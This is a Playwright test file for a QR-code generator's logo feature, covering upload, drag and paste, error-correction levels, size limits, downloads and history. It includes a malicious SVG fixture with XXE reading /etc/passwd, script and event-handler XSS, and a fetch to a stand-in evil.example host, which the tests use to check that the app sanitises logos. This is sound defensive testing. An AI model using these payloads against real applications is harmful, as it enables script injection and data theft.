// Logos: adding one (choose, drop, paste), malicious SVGs, the error
// correction it needs, its size limits, downloads, and history.
'use strict';

const fs = require('node:fs');
const { test, expect } = require('@playwright/test');
const { openApp, fillSample, saveDownload, readHistory, decodeCanvas, decodePngFile, decodeSvgFile, SAMPLES } = require('./helpers.js');

// A small PNG logo (a dark square with a light band), made in the page.
async function pngLogo(page) {
  const b64 = await page.evaluate(() => {
    const c = document.createElement('canvas');
    c.width = 120;
    c.height = 80;
    const x = c.getContext('2d');
    x.fillStyle = '#333333';
    x.fillRect(0, 0, 120, 80);
    x.fillStyle = '#dddddd';
    x.fillRect(10, 30, 100, 20);
    return c.toDataURL('image/png').split(',')[1];
  });
  return { name: 'logo.png', mimeType: 'image/png', buffer: Buffer.from(b64, 'base64') };
}

const EVIL_SVG = `<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 10 10" onload="alert('onload')">
  <script>alert('script'); fetch('https://evil.example/steal')</script>
  <image xlink:href="https://evil.example/track.png" width="10" height="10"/>
  <use href="https://evil.example/sprite.svg#a"/>
  <style>@import url(https://evil.example/a.css); circle { fill: url(https://evil.example/f) }</style>
  <foreignObject width="10" height="10"><body xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.example/x" onerror="alert('fo')"/></body></foreignObject>
  <a href="javascript:alert('link')"><circle cx="5" cy="5" r="5" fill="#2b2b2b" onclick="alert('click')"/></a>
  <set attributeName="href" to="javascript:alert('set')"/>
  <text>&xxe;</text>
</svg>`;

async function scanCheckSettled(page) {
  await expect(page.locator('#scanCheck')).not.toHaveAttribute('aria-busy', 'true', { timeout: 15000 });
  await expect(page.locator('#scanCheck')).not.toBeEmpty();
}

test.describe('adding a logo', () => {
  test('choosing a PNG: error correction goes to H and back, both downloads scan, history says it wasn’t saved', async ({ page }, testInfo) => {
    test.slow(); // three outputs, each decoded with two readers, and two downloads
    await openApp(page);
    await fillSample(page, 'text');
    const payload = SAMPLES.text.payload;
    await expect(page.locator('#ecl-M')).toBeChecked();
    await expect(page.locator('#logoOptions')).toBeHidden();

    await page.locator('#logoFile').setInputFiles(await pngLogo(page));
    await expect(page.locator('#logoMessage')).toHaveText('Logo added. Error correction is now H, so the code still scans with the logo. It goes back to M when you remove the logo.');
    await expect(page.locator('#ecl-H')).toBeChecked();
    await expect(page.locator('#ecl-L')).toBeDisabled();
    await expect(page.locator('#logoOptions')).toBeVisible();
    await expect(page.locator('#logoThumb')).toBeVisible();
    await expect(page.getByRole('button', { name: 'Change logo' })).toBeVisible();
    await scanCheckSettled(page);
    await expect(page.locator('#scanCheck')).toHaveText('Scans correctly');
    // The canvas isn't tainted: it can still be read back.
    expect(await decodeCanvas(page)).toEqual({ jsqr: payload, zxing: payload });

    const svgPath = testInfo.outputPath('logo.svg');
    await saveDownload(page, '#downloadSvg', svgPath);
    expect(fs.readFileSync(svgPath, 'utf8')).toMatch(/<image x="[\d.]+" y="[\d.]+" width="[\d.]+" height="[\d.]+" href="data:image\/png;base64,/);
    expect(await decodeSvgFile(svgPath)).toEqual({ jsqr: payload, zxing: payload });
    const pngPath = testInfo.outputPath('logo.png');
    await saveDownload(page, '#downloadPng', pngPath);
    expect(await decodePngFile(pngPath)).toEqual({ jsqr: payload, zxing: payload });

    // History keeps the code and its style, but not the picture.
    const [entry] = await readHistory(page);
    expect(entry.logoOmitted).toBe(true);
    expect(entry.ecl).toBe('H');
    expect(JSON.stringify(entry)).not.toMatch(/data:image\/png;base64,(?!iVBOR)/);
    await expect(page.locator('#historyList .history-note').first()).toHaveText('Logo not saved');
    await expect(page.locator('#historyList button').first()).toHaveAttribute('aria-label', /\(logo not saved\)$/);

    await page.getByRole('button', { name: 'Remove logo' }).click();
    await expect(page.locator('#logoMessage')).toHaveText('Logo removed. Error correction is back to M.');
    await expect(page.locator('#ecl-M')).toBeChecked();
    await expect(page.locator('#ecl-L')).toBeEnabled();
    await expect(page.locator('#logoOptions')).toBeHidden();
    await expect(page.getByRole('button', { name: 'Add logo' })).toBeFocused();
  });

  test('a malicious SVG logo: nothing runs, nothing loads, and the download holds only the cleaned drawing', async ({ page }, testInfo) => {
    test.slow(); // two outputs decoded with two readers, and a download
    const dialogs = [];
    page.on('dialog', (d) => { dialogs.push(d.message()); d.dismiss(); });
    const { external, errors } = await openApp(page);
    await fillSample(page, 'phone');
    const payload = SAMPLES.phone.payload;
    await page.locator('#logoFile').setInputFiles({ name: 'logo.svg', mimeType: 'image/svg+xml', buffer: Buffer.from(EVIL_SVG) });
    await expect(page.locator('#logoMessage')).toContainText('Logo added.');
    await scanCheckSettled(page);
    await expect(page.locator('#scanCheck')).toHaveText('Scans correctly');
    expect(await decodeCanvas(page)).toEqual({ jsqr: payload, zxing: payload });
    // The logo is shown as an image, never put into the page as SVG.
    expect(await page.locator('#logoThumb').getAttribute('src')).toMatch(/^data:image\/svg\+xml;base64,/);
    await expect(page.locator('form svg circle')).toHaveCount(0);

    const svgPath = testInfo.outputPath('evil.svg');
    await saveDownload(page, '#downloadSvg', svgPath);
    const out = fs.readFileSync(svgPath, 'utf8');
    const embedded = Buffer.from(out.match(/href="data:image\/svg\+xml;base64,([^"]+)"/)[1], 'base64').toString('utf8');
    expect(embedded).toMatch(/<circle cx="5" cy="5" r="5" fill="#2b2b2b"><\/circle>/);
    expect(embedded).not.toMatch(/script|onload|onclick|onerror|alert|evil|javascript|foreignObject|<set|<image|passwd/);
    expect(await decodeSvgFile(svgPath)).toEqual({ jsqr: payload, zxing: payload });

    await page.waitForTimeout(500);
    expect(dialogs).toEqual([]);
    expect(external).toEqual([]);
    expect(errors).toEqual([]);
  });

  test('dropping and pasting an image add it too; text fields still paste text', async ({ page }) => {
    await openApp(page);
    await fillSample(page, 'text');
    const logo = await pngLogo(page);
    const b64 = logo.buffer.toString('base64');
    // Drop onto the logo area.
    await page.evaluate((data) => {
      const bytes = Uint8Array.from(atob(data), (ch) => ch.charCodeAt(0));
      const dt = new DataTransfer();
      dt.items.add(new File([bytes], 'dropped.png', { type: 'image/png' }));
      document.getElementById('logoDrop').dispatchEvent(new DragEvent('drop', { dataTransfer: dt, bubbles: true, cancelable: true }));
    }, b64);
    await expect(page.locator('#logoMessage')).toContainText('Logo added.');
    await page.getByRole('button', { name: 'Remove logo' }).click();

    // Pasting into a text field doesn't take it as a logo. (Firefox ignores
    // clipboardData passed to the ClipboardEvent constructor, so it's attached
    // to the event directly, as in read.spec.js.)
    const paste = (target) => page.evaluate(([data, sel]) => {
      const bytes = Uint8Array.from(atob(data), (ch) => ch.charCodeAt(0));
      const dt = new DataTransfer();
      dt.items.add(new File([bytes], 'pasted.png', { type: 'image/png' }));
      const e = new ClipboardEvent('paste', { bubbles: true, cancelable: true });
      Object.defineProperty(e, 'clipboardData', { value: dt });
      (sel ? document.querySelector(sel) : document.body).dispatchEvent(e);
    }, [b64, target]);
    await paste('#text-content');
    await page.waitForTimeout(300);
    await expect(page.locator('#logoOptions')).toBeHidden();
    // Pasting anywhere else in Create mode does.
    await paste(null);
    await expect(page.locator('#logoMessage')).toContainText('Logo added.');
    await expect(page.locator('#logoOptions')).toBeVisible();
  });

  test('files that aren’t images are refused, whatever they are called', async ({ page }) => {
    await openApp(page);
    await fillSample(page, 'text');
    await page.locator('#logoFile').setInputFiles({ name: 'logo.png', mimeType: 'image/png', buffer: Buffer.from('<html><script>alert(1)</script></html>') });
    await expect(page.locator('#logoMessage')).toHaveText('Use a PNG, JPG, WebP or SVG image for the logo.');
    await expect(page.locator('#logoMessage')).toHaveAttribute('data-kind', 'error');
    await page.locator('#logoFile').setInputFiles({ name: 'logo.svg', mimeType: 'image/svg+xml', buffer: Buffer.from('<svg>' + '<g>'.repeat(100) + '</svg>') });
    await expect(page.locator('#logoMessage')).toHaveText('That SVG is too complex to use as a logo.');
    await expect(page.locator('#logoOptions')).toBeHidden();
    await expect(page.locator('#ecl-M')).toBeChecked();
  });
});

test.describe('logo size and error correction', () => {
  test('the size limit follows the level; a level the user picks stays after removing the logo', async ({ page }) => {
    await openApp(page);
    await fillSample(page, 'text');
    await page.locator('#logoFile').setInputFiles(await pngLogo(page));
    await expect(page.locator('#logoSize')).toHaveAttribute('max', '25');
    await page.locator('#logoSize').evaluate((el) => { el.value = '25'; el.dispatchEvent(new Event('input', { bubbles: true })); });
    await expect(page.locator('#logoSizeOutput')).toHaveText('25%');

    await page.locator('label[for="ecl-Q"]').click();
    await expect(page.locator('#logoSize')).toHaveAttribute('max', '20');
    await expect(page.locator('#logoSizeOutput')).toHaveText('20%');
    await expect(page.locator('#logoSizeHelp')).toHaveText('Of the code’s width. Up to 20% at error correction Q, so the code still scans.');
    await page.locator('label[for="ecl-M"]').click();
    await expect(page.locator('#logoSizeOutput')).toHaveText('12.5%');
    await scanCheckSettled(page);
    await expect(page.locator('#scanCheck')).toHaveText('Scans correctly');

    // The user chose M with the logo on, so removing the logo leaves M.
    await page.locator('label[for="ecl-Q"]').click();
    await page.getByRole('button', { name: 'Remove logo' }).click();
    await expect(page.locator('#logoMessage')).toHaveText('Logo removed.');
    await expect(page.locator('#ecl-Q')).toBeChecked();
  });

  test('loading a history entry made with a logo asks for it again; one made without takes it off', async ({ page }) => {
    await openApp(page);
    await fillSample(page, 'phone');
    await page.locator('#logoFile').setInputFiles(await pngLogo(page));
    await expect.poll(async () => ((await readHistory(page))[0] || {}).logoOmitted, { timeout: 5000 }).toBe(true);
    await page.reload();
    await page.locator('#historyList button').first().click();
    await expect(page.locator('#logoMessage')).toHaveText('This code had a logo, which isn’t saved in history. Add it again to use it.');
    await expect(page.locator('#ecl-H')).toBeChecked();
  });
});

test('a new logo starts at 20% whatever the level was before', async ({ page }) => {
  await openApp(page);
  await fillSample(page, 'text');
  await page.locator('label[for="ecl-M"]').click();
  await page.locator('#logoFile').setInputFiles(await pngLogo(page));
  await expect(page.locator('#logoSizeOutput')).toHaveText('20%');
  await expect(page.locator('#logoSize')).toHaveValue('20');
});

test('dots with rounded corners and a logo on a small code show a warning', async ({ page }) => {
  await openApp(page);
  await fillSample(page, 'phone');
  await page.locator('label[for="modules-dots"]').click();
  await page.locator('label[for="eyeFrame-rounded"]').click();
  await page.locator('label[for="eyeBall-rounded"]').click();
  await expect(page.locator('#logoWarning')).toBeEmpty();
  await page.locator('#logoFile').setInputFiles(await pngLogo(page));
  await expect(page.locator('#logoWarning')).toHaveText('On a code this small, dots with rounded corners and a logo are hard for some scanners to read. Use square or circle corners, or another module shape.');
  await page.locator('label[for="eyeFrame-circle"]').click();
  await page.locator('label[for="eyeBall-circle"]').click();
  await expect(page.locator('#logoWarning')).toBeEmpty();
});
